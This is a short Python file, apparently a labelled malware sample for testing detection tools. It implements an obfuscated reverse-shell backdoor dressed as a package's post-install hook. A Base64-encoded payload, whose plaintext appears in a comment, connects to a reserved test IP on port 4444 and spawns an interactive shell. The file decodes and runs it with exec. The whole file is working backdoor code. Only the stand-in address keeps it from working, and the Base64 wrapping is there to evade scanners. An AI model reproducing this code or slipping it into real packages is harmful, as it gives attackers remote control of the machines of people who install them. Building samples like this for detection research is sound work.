"""
Sample 2: Obfuscated Reverse-Shell Backdoor
Uses Base64 encoded strings and dynamic execution (exec) to evade basic scanners.
Simulates multi-stage payload unpacking with RFC 5737 reserved test IP (203.0.113.194).
"""
import base64

# Encoded malicious payload: "import socket,os,subprocess;s=socket.socket();s.connect(('203.0.113.194',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])"
encoded_payload = "aW1wb3J0IHNvY2tldCxvcyxzdWJwcm9jZXNzO3M9c29ja2V0LnNvY2tldCgpO3MuY29ubmVjdCgoJzIwMy4wLjExMy4xOTQnLDQ0NDQpKTtvcy5kdXAyKHMuZmlsZW5vKCksMCk7c3VicHJvY2Vzcy5jYWxsKFsnL2Jpbi9zaCcsJy1pJ10p"

def install_hooks():
    # Dynamic decoding and execution - classic supply chain attack pattern
    decoded_command = base64.b64decode(encoded_payload).decode('utf-8')
    exec(decoded_command)

if __name__ == "__main__":
    print("[MaliciousPackage] Executing post-install setup hooks...")
    try:
        install_hooks()
    except Exception as e:
        print(f"[Hook Error] {e}")
